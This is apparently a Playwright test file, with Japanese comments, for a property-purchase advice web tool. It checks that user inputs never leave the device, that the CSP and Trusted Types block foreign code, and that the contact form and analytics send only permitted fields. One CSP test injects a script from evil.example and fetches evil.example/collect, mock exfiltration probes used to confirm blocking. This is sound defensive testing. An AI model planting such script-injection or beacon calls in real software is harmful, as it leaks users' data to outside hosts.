// 設計書9章「外部送信のテスト」と、CSP・お問い合わせ・解析の確かめ（INV-1・INV-3・INV-4）
import { expect, test, type Page, type Request } from '@playwright/test';
import { validateEvent } from '../packages/schema/src/index';
import { STEPS, go, openWith, sample } from './helpers';

// 目印になる数字と言葉。どの通信にも出てはいけない
const CANARY_NUM = '987654';
const CANARY_WORD = 'カナリア目印ことば';

function record(page: Page) {
  const reqs: Request[] = [];
  page.on('request', (r) => reqs.push(r));
  return reqs;
}

async function useWholeTool(page: Page) {
  await page.locator('#memo').fill(`${CANARY_WORD}。営業に節税と言われた`);
  await go(page, 'you');
  await page.locator('#i-savings').fill(CANARY_NUM);
  await go(page, 'home');
  await page.locator('#i-price').fill('4321');
  await go(page, 'money');
  await page.locator('[data-go="result"]').click();
  await page.locator('#t-price').fill('3000');
  await page.locator('#t-save').click();
  await go(page, 'story');
  await page.locator('#seg [data-s="bad"]').click();
  await go(page, 'advice');
  await page.locator('#adv label.chk input').first().check();
}

test('最後まで使っても、外へ出る通信はない（書体もこのサイトから読む。DEC-030）（公開版） @cross', async ({ page }) => {
  const reqs = record(page);
  await openWith(page, sample('sales'), 'why');
  await useWholeTool(page);
  const external = reqs.map((r) => new URL(r.url())).filter((u) => u.origin !== 'http://127.0.0.1:4173');
  expect(external.map((u) => u.href)).toEqual([]);
  // 書体はこのサイトの /fonts/ から読んでいる
  expect(reqs.some((r) => /\/fonts\/[^/]+\.woff2$/.test(new URL(r.url()).pathname))).toBe(true);
  for (const r of reqs) {
    const all = r.url() + (r.postData() ?? '');
    expect(all).not.toContain(CANARY_NUM);
    expect(all).not.toContain(encodeURIComponent(CANARY_WORD));
    expect(all).not.toContain(CANARY_WORD);
  }
  // 端末の外に送らないぶん、端末の中には残っている
  const saved = await page.evaluate(() => localStorage.getItem('ooya-v1'));
  expect(saved).toContain(CANARY_NUM);
  // 解析を使わない版は、ランダムな ID も作らない
  expect(await page.evaluate(() => localStorage.getItem('ooya-cid'))).toBeNull();
});

test('CSP が、許していない外部スクリプトと通信を止める', async ({ page }) => {
  await openWith(page, sample('old'), 'why');
  const csp = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute('content');
  expect(csp).toContain("default-src 'none'");
  // 通信を許すのは、お問い合わせの送り先（Apps Script と、その応答の転送先）だけ（DEC-017）
  expect(csp).toContain('connect-src https://script.google.com https://script.googleusercontent.com;');
  expect(csp).toContain("require-trusted-types-for 'script'");
  const result = await page.evaluate(async () => {
    const out: string[] = [];
    document.addEventListener('securitypolicyviolation', (e) => out.push(e.violatedDirective));
    // Trusted Types があるので、script の src を文字列で入れること自体が止まる
    try {
      const s = document.createElement('script');
      s.src = 'https://evil.example/tag.js';
      document.head.appendChild(s);
      out.push('script-ok');
    } catch {
      out.push('script-blocked');
    }
    try {
      await fetch('https://evil.example/collect?x=1');
      out.push('fetch-ok');
    } catch {
      out.push('fetch-blocked');
    }
    try {
      // eslint-disable-next-line no-restricted-properties -- Trusted Types が止めることを確かめるテスト
      document.body.innerHTML = '<p>x</p>';
      out.push('innerHTML-ok');
    } catch {
      out.push('innerHTML-blocked');
    }
    await new Promise((r) => setTimeout(r, 300));
    return out;
  });
  expect(result).toContain('fetch-blocked');
  expect(result).toContain('innerHTML-blocked');
  expect(result).toContain('script-blocked');
});

test('「外部送信について」が、実際の送信先と一致する（公開版）', async ({ page }) => {
  await openWith(page, sample('old'), 'external');
  const table = page.locator('#s-external table').first();
  await expect(table.locator('tbody tr')).toHaveCount(1);
  // 書体はこのサイトから配るので、送信先に Google Fonts は出ない（DEC-030）
  await expect(page.locator('#s-external')).not.toContainText('Google Fonts');
  await expect(table).toContainText('Google Apps Script');
  await expect(page.locator('#s-external')).toContainText('アクセス解析・広告は、いまは行っていません');
  await openWith(page, sample('old'), 'privacy');
  await expect(page.locator('#s-privacy')).toContainText('Google スプレッドシートに記録');
});

// 公開版のお問い合わせは、ホームページ（withub.jp）と共用の Google Apps Script に送る（DEC-017）。
// テストでは送り先をまねて、本物には送らない。
const GAS = 'https://script.google.com/macros/s/**';
const gasReply = (data: unknown) => ({
  status: 200,
  contentType: 'application/json',
  headers: { 'access-control-allow-origin': '*' },
  body: JSON.stringify(data),
});

async function fillContact(page: Page, kind: string, body: string) {
  await page.locator('#c-name').fill('たろう');
  await page.locator('#c-email').fill('taro@example.com');
  await page.locator('#c-kind').selectOption(kind);
  await page.locator('#c-body').fill(body);
  await page.locator('#c-agree').check();
}

test('お問い合わせ（公開版）: 注意書きに投資判断・税務だけを書き、医療・介護は書かない', async ({ page }) => {
  await openWith(page, sample('old'), 'contact');
  const s = page.locator('#s-contact');
  await expect(s).toContainText('このサイトでは、投資判断・税務に関する個別のご相談にはお答えできません。');
  await expect(s).not.toContainText('医療');
  await expect(s).not.toContainText('介護');
  await expect(s).not.toContainText('準備中');
  await expect(page.locator('#c-email')).toBeEnabled();
});

test('お問い合わせ（公開版）: ホームページと同じ形で送り、判定ツールの入力は含めない @cross', async ({
  page,
}) => {
  let body = '';
  await page.route(GAS, async (route) => {
    body = route.request().postData() ?? '';
    await route.fulfill(gasReply({ ok: true }));
  });
  await openWith(page, { ...sample('sales'), savings: CANARY_NUM, memo: CANARY_WORD }, 'contact');
  await page.locator('button[type="submit"]').click();
  await expect(page.locator('#e-name')).toBeVisible();
  await fillContact(page, '使い方', '使い方を教えてください');
  await page.locator('button[type="submit"]').click();
  await expect(page.locator('#s-contact')).toContainText('お問い合わせを受け付けました');
  await expect(page.locator('#c-body')).toHaveValue('');
  const sent = new URLSearchParams(body);
  expect([...sent.keys()].sort()).toEqual(['_gotcha', 'email', 'message', 'name', 'topic']);
  expect(sent.get('name')).toBe('たろう');
  expect(sent.get('email')).toBe('taro@example.com');
  // どのサイトからのお問い合わせかが、記録と通知メールでわかる
  expect(sent.get('topic')).toBe('大家さんになる前に：使い方');
  expect(sent.get('message')).toBe('使い方を教えてください');
  expect(sent.get('_gotcha')).toBe('');
  expect(body).not.toContain(CANARY_NUM);
  expect(body).not.toContain(encodeURIComponent(CANARY_WORD));
  expect(body).not.toContain(CANARY_WORD);
});

test('お問い合わせ（公開版）: 受信側が断ったら、書いた内容を残して「もう一度送る」を出す', async ({ page }) => {
  await page.route(GAS, (route) => route.fulfill(gasReply({ ok: false, error: 'too_many_requests' })));
  await openWith(page, sample('old'), 'contact');
  await fillContact(page, '不具合', '表示がおかしいです');
  await page.locator('button[type="submit"]').click();
  await expect(page.locator('#s-contact [role="alert"]')).toContainText('送信できませんでした');
  await expect(page.locator('#c-body')).toHaveValue('表示がおかしいです');
  await expect(page.locator('button[type="submit"]')).toHaveText('もう一度送る');
});

test.describe('解析とお問い合わせを有効にした版', () => {
  test.use({ baseURL: 'http://127.0.0.1:4174' });

  test('解析は許可リストの項目だけを送り、入力も結果も送らない', async ({ page }) => {
    const beacons: string[] = [];
    await page.route('**/collect', async (route) => {
      beacons.push(route.request().postData() ?? '');
      await route.fulfill({ status: 204 });
    });
    const reqs = record(page);
    await openWith(page, sample('sales'), 'why');
    await useWholeTool(page);
    await expect.poll(() => beacons.length).toBeGreaterThan(5);
    const events = beacons.map((b) => JSON.parse(b) as Record<string, unknown>);
    for (const e of events) expect(validateEvent(e), JSON.stringify(e)).toEqual(e);
    const names = new Set(events.map((e) => e.e));
    for (const n of ['screen_view', 'judge_run', 'slider_use', 'scenario_switch']) expect(names).toContain(n);
    expect(events.filter((e) => e.e === 'slider_use')).toHaveLength(1);
    for (const r of reqs) {
      const all = r.url() + (r.postData() ?? '');
      expect(all).not.toContain(CANARY_NUM);
      expect(all).not.toContain(CANARY_WORD);
    }
    const cid = await page.evaluate(() => localStorage.getItem('ooya-cid'));
    expect(cid).toMatch(/^[0-9a-f-]{36}$/);
  });

  test('お問い合わせ: 判定ツールの入力は含めず、成功したら受付番号を出してフォームを空にする', async ({
    page,
  }) => {
    let body = '';
    await page.route('**/collect', (r) => r.fulfill({ status: 204 }));
    await page.route('**/contact', async (route) => {
      body = route.request().postData() ?? '';
      await route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ receipt: '7K3M9QZ2' }),
      });
    });
    await openWith(page, { ...sample('sales'), savings: CANARY_NUM, memo: CANARY_WORD }, 'contact');
    await page.locator('#c-send, button[type="submit"]').click();
    await expect(page.locator('#e-email')).toBeVisible();
    await page.locator('#c-name').fill('たろう');
    await page.locator('#c-email').fill('taro@example.com');
    await page.locator('#c-kind').selectOption('使い方');
    await page.locator('#c-body').fill('使い方を教えてください');
    await page.locator('#c-agree').check();
    await page.locator('button[type="submit"]').click();
    await expect(page.locator('#s-contact')).toContainText('7K3M9QZ2');
    await expect(page.locator('#c-body')).toHaveValue('');
    const sent = JSON.parse(body) as Record<string, unknown>;
    expect(Object.keys(sent).sort()).toEqual(['agree', 'body', 'email', 'hp', 'kind', 'name']);
    expect(body).not.toContain(CANARY_NUM);
    expect(body).not.toContain(CANARY_WORD);
  });

  test('お問い合わせ: 失敗したら、書いた内容を残し、窓口のメールアドレスを示す', async ({ page }) => {
    await page.route('**/collect', (r) => r.fulfill({ status: 204 }));
    await page.route('**/contact', (r) => r.fulfill({ status: 500, body: 'x' }));
    await openWith(page, sample('old'), 'contact');
    await page.locator('#c-name').fill('たろう');
    await page.locator('#c-email').fill('taro@example.com');
    await page.locator('#c-kind').selectOption('不具合');
    await page.locator('#c-body').fill('表示がおかしいです');
    await page.locator('#c-agree').check();
    await page.locator('button[type="submit"]').click();
    await expect(page.locator('#s-contact [role="alert"]')).toContainText('contact@example.invalid');
    await expect(page.locator('#c-body')).toHaveValue('表示がおかしいです');
    await expect(page.locator('button[type="submit"]')).toHaveText('もう一度送る');
  });

  test('「外部送信について」に、解析のイベント表が出る', async ({ page }) => {
    await page.route('**/collect', (r) => r.fulfill({ status: 204 }));
    await openWith(page, sample('old'), 'external');
    await expect(page.locator('#s-external')).toContainText('scenario_switch');
    await expect(page.locator('#s-external')).toContainText('お問い合わせのフォームに書いた内容だけ');
  });
});

test('画面を移るたびに、見出しへフォーカスが移る', async ({ page }) => {
  await openWith(page, sample('old'), 'why');
  for (const s of STEPS.slice(1)) {
    await page.locator(`[data-go="${s}"]`).first().click();
    await expect(page.locator('[data-screen-heading]').first()).toBeFocused();
  }
});
